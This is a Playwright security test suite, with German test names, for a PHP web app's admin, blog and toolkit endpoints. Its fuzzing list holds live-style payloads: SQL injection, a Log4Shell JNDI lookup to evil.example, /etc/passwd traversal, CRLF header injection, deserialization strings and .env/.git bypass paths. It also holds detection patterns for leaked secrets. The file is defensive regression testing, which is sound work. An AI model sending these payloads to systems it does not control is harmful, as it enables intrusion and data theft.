const { test, expect } = require('../../fixtures');
const {
	BASE_URL,
	PHP_ERROR_PATTERN,
	gotoApp,
	waitForAppReady
} = require('../../helpers');

const SQL_ERROR_PATTERN = /(?:SQLSTATE\[|PDOException|mysqli_sql_exception|SQLite3?Exception|sqlite3?\.? error|unrecognized token:|You have an error in your SQL|SQL syntax[^<]{0,80}(?:error|near)|near\s+"[^"]+":\s+syntax error)/i;
const SENSITIVE_MARKERS = ['root:x:0:0', '[core]', 'REF: refs/', 'LOCAL_PORT', 'function checkElementsInAllowedTypes', 'function _js'];

function hasAny(text, markers) {
	return markers.find((marker) => text.includes(marker));
}

test.describe('Erweiterte Safety- und Security-Prüfungen: Auth, Fuzzing, Methoden, Fehlerdisclosure, Datenschutz', () => {
	test('Admin-Seiten geben ohne gültige Session nichts preis und sind gegen SQLi/CSRF/gefälschte Cookies gehärtet', async ({ request }) => {
		test.setTimeout(180000);
		const problems = [];
		const adminPages = [
			'blog/stats.php',
			'blog/feedback.php?embed=1',
			'blog/questions.php'
		];
		const adminMarkers = ['Sign out', 'Export CSV', 'Download SQLite backup', 'Clear answer cache', 'Delete cached log entries'];
		for (const page of adminPages) {
			for (const headers of [
				{},
				{ Cookie: 'mnstats=forged; mn_stats_admin=forged-token; mn_stats_exclude=1' }
			]) {
				const response = await request.get(page, { headers, failOnStatusCode: false, timeout: 20000 });
				const body = await response.text().catch(() => '');
				if (response.status() >= 500) problems.push(`${page}: HTTP ${response.status()} ohne Auth`);
				if (PHP_ERROR_PATTERN.test(body)) problems.push(`${page}: PHP error text ohne Auth`);
				for (const marker of adminMarkers) {
					if (body.includes(marker)) problems.push(`${page}: Admin-Markierung "${marker}" ohne Auth sichtbar`);
				}
				const cookies = String(response.headers()['set-cookie'] || '');
				if (/mn_stats_admin=/i.test(cookies)) problems.push(`${page}: Admin-Cookie ohne Login gesetzt`);
			}
		}

		const sqliLogin = await request.post('blog/stats.php', {
			form: {
				action: 'login',
				password: "' OR '1'='1' -- ",
				csrf: 'invalid'
			},
			failOnStatusCode: false
		});
		const sqliBody = await sqliLogin.text().catch(() => '');
		if (sqliLogin.status() >= 500) problems.push(`blog/stats.php: HTTP ${sqliLogin.status()} bei SQLi-Login`);
		if (PHP_ERROR_PATTERN.test(sqliBody) || SQL_ERROR_PATTERN.test(sqliBody)) problems.push('blog/stats.php: Fehlertext bei SQLi-Login');
		if (sqliBody.includes('Sign out')) problems.push('blog/stats.php: SQLi-Login hat Admin-Zugriff erzeugt');
		if (/mn_stats_admin=/i.test(String(sqliLogin.headers()['set-cookie'] || ''))) problems.push('blog/stats.php: SQLi-Login setzte Admin-Cookie');

		expect(problems.slice(0, 40), `Admin-Auth-Probleme:\n${problems.join('\n')}`).toEqual([]);
	});

	test('fuzzet Kern-Endpunkte mit Nullbytes, CRLF, ungültigem UTF-8, Overlength, LDAP/XPath/Log4Shell/Deserialisierung', async ({ request }) => {
		test.setTimeout(300000);
		const endpoints = [
			'index.php', 'error.php?code=404', 'eoy.php?datum=1', 'stats.php',
			'traindata/index.php?dataset=and', 'traindata/zip.php?dataset=and',
			'api/save_error_log.php', 'blog/search.php', 'blog/headings.php?lesson=index',
			'blog/stats.php', 'blog/feedback.php?embed=1', 'blog/questions.php',
			'blog/image.php?f=missing.jpg', 'blog/track.php', 'blog/feedback_track.php'
		];
		const paramNames = ['q', 'id', 'path', 'file', 'name', 'lang', 'search', 'lesson', 'dataset', 'view', 'redirect', 'url'];
		const payloads = [
			'\u0000', '\r\nX-Injected: 1', '\uFFFD\uFFFE', 'A'.repeat(400),
			'*)(uid=*))(|(uid=*', "' OR 1=1 -- ", '${jndi:ldap://evil.example/a}',
			'O:8:"stdClass":0:{}', 'phar://../../etc/passwd', '../../../../etc/passwd', '{{7*7}}',
			'%0d%0aSet-Cookie:%20pwned=1'
		];
		const problems = [];
		let requests = 0;

		for (const endpoint of endpoints) {
			for (const payload of payloads) {
				const qs = new URLSearchParams();
				for (const name of paramNames) qs.set(name, payload);
				const separator = endpoint.includes('?') ? '&' : '?';
				const target = `${endpoint}${separator}${qs.toString()}`;
				try {
					const response = await request.get(target, { failOnStatusCode: false, timeout: 20000 });
					requests++;
					const status = response.status();
					const headers = response.headers();
					const body = await response.text().catch(() => '');
					if (status >= 500) problems.push(`${endpoint} [${payload.slice(0, 12)}]: HTTP ${status}`);
					if (status === 414) problems.push(`${endpoint} [${payload.slice(0, 12)}]: Query zu lang (414)`);
					if (PHP_ERROR_PATTERN.test(body)) problems.push(`${endpoint}: PHP error text`);
					if (SQL_ERROR_PATTERN.test(body)) problems.push(`${endpoint}: SQL error text`);
					if (hasAny(body, SENSITIVE_MARKERS)) problems.push(`${endpoint}: sensitive marker`);
					if (headers['x-injected'] || headers['pwned']) problems.push(`${endpoint}: Header-Injection (${headers['x-injected'] || headers['pwned']})`);
				} catch (e) {
					problems.push(`${endpoint}: request failed: ${e.message}`);
				}
			}
		}

		expect(requests).toBeGreaterThan(150);
		expect(problems.slice(0, 50), `Erweiterte Payload-Probleme:\n${problems.join('\n')}`).toEqual([]);
	});

	test('prüft die erweiterte HTTP-Methodenmatrix auf Toolkit- und Blog-Endpunkten', async ({ request }) => {
		test.setTimeout(240000);
		const endpoints = [
			'blog/search.php', 'blog/headings.php?lesson=index', 'blog/stats.php',
			'blog/feedback.php?embed=1', 'blog/questions.php', 'blog/ask.php',
			'blog/track.php', 'blog/feedback_track.php', 'traindata/index.php?dataset=and',
			'traindata/zip.php?dataset=and', 'stats.php', 'eoy.php', 'translations.php?print=1'
		];
		const methods = ['HEAD', 'OPTIONS', 'PUT', 'DELETE', 'PATCH'];
		const problems = [];

		for (const endpoint of endpoints) {
			for (const method of methods) {
				try {
					const response = await request.fetch(endpoint, { method, failOnStatusCode: false, timeout: 20000 });
					const status = response.status();
					if (status >= 500) problems.push(`${method} ${endpoint}: HTTP ${status}`);
					if (method !== 'HEAD') {
						const body = await response.text().catch(() => '');
						if (PHP_ERROR_PATTERN.test(body)) problems.push(`${method} ${endpoint}: PHP error text`);
						if (hasAny(body, SENSITIVE_MARKERS)) problems.push(`${method} ${endpoint}: sensitive marker`);
					}
				} catch (e) {
					problems.push(`${method} ${endpoint}: request failed: ${e.message}`);
				}
			}
		}

		expect(problems.slice(0, 50), `Methodenmatrix-Probleme:\n${problems.join('\n')}`).toEqual([]);
	});

	test('Fehlerseiten leaken keine Serverpfade und Case-/Encoding-Bypässe öffnen keine geschützten Dateien', async ({ request }) => {
		test.setTimeout(180000);
		const problems = [];
		const errorResponses = [
			'does-not-exist-e2e-route',
			'error.php?code=500',
			'traindata/index.php?dataset=../etc',
			'traindata/zip.php?dataset=../etc',
			'api/save_error_log.php',
			'blog/headings.php?lesson=../etc',
			'blog/image.php?f=../etc/passwd'
		];
		for (const target of errorResponses) {
			const response = await request.get(target, { failOnStatusCode: false, timeout: 15000 });
			const body = await response.text().catch(() => '');
			if (response.status() >= 500 && target === 'does-not-exist-e2e-route') problems.push(`${target}: HTTP ${response.status()}`);
			for (const leak of ['/var/www/', 'Stack trace:', '#0 ', 'Fatal error', 'Warning:', 'Notice:', 'Deprecated:', 'SQLSTATE']) {
				if (body.includes(leak)) problems.push(`${target}: Fehlerdisclosure "${leak}"`);
			}
		}

		const bypassPaths = [
			'SERVER-STATUS', 'server-status', 'server-info', '/.ENV', '/.GIT/CONFIG',
			'//.env', '/./.env', '/css/../.env', '/tests/e2e/fixtures.js',
			'/E2E-ARTIFACTS/progress.json', '/php_files/get_number_of_model_names.php/../current_status.php',
			'/tabs%2fdata.php', '/blog/tenminutes/lang%2fde%2fshared.php',
			'/index.php/../.env', '/.%2e/.env'
		];
		for (const target of bypassPaths) {
			const absoluteTarget = BASE_URL.replace(/\/+$/, '') + (target.startsWith('/') ? target : '/' + target);
			const response = await request.get(absoluteTarget, { failOnStatusCode: false, timeout: 15000 });
			const body = await response.text().catch(() => '');
			if (response.status() === 200) problems.push(`${target}: HTTP 200 (Bypass/Exposure)`);
			if (response.status() >= 500) problems.push(`${target}: HTTP ${response.status()}`);
			if (hasAny(body, SENSITIVE_MARKERS)) problems.push(`${target}: sensitive marker`);
			if (/Index of \//i.test(body)) problems.push(`${target}: Directory-Listing`);
		}

		expect(problems.slice(0, 50), `Fehler-/Bypass-Probleme:\n${problems.join('\n')}`).toEqual([]);
	});

	test('Browser-Safety: localStorage bleibt erhalten, keine externen oder Telemetrie-Requests bei normaler Nutzung', async ({ page }) => {
		test.setTimeout(180000);
		const origin = new URL(BASE_URL).origin;
		await gotoApp(page, 'index.php?architecture=and_xor&no_jump_to_interesting_tab=1');
		await page.evaluate(() => {
			localStorage.setItem('asanai-e2e-sentinel', 'keep-me');
			localStorage.setItem('blog_topics_pref_sentinel', 'keep-me-too');
		});

		const requests = [];
		page.on('request', (request) => requests.push(request.url()));
		await page.evaluate(async () => {
			$('#visualization_tab_label').trigger('click');
			await delay(100);
			$('#predict_tab_label').trigger('click');
			await delay(100);
			$('#training_data_tab_label').trigger('click');
			await delay(100);
		});
		await page.waitForTimeout(500);

		for (const url of requests) {
			try {
				const parsed = new URL(url);
				if (parsed.protocol === 'data:' || parsed.protocol === 'blob:') continue;
				if (parsed.origin !== origin) {
					expect.fail(`Externer Request während normaler Nutzung: ${url}`);
				}
				if (/\/(?:api\/save_error_log\.php|track\.php|feedback_track\.php)/i.test(parsed.pathname)) {
					expect.fail(`Telemetrie-/Fehlerreport-Request ohne Nutzeraktion: ${url}`);
				}
			} catch (e) {
				if (String(e).includes('Externer Request') || String(e).includes('Telemetrie')) throw e;
			}
		}

		await page.reload({ waitUntil: 'domcontentloaded', timeout: 60000 });
		await waitForAppReady(page, 180000);
		const stored = await page.evaluate(() => ({
			sentinel: localStorage.getItem('asanai-e2e-sentinel'),
			sentinel2: localStorage.getItem('blog_topics_pref_sentinel')
		}));
		expect(stored.sentinel).toBe('keep-me');
		expect(stored.sentinel2).toBe('keep-me-too');
	});
});
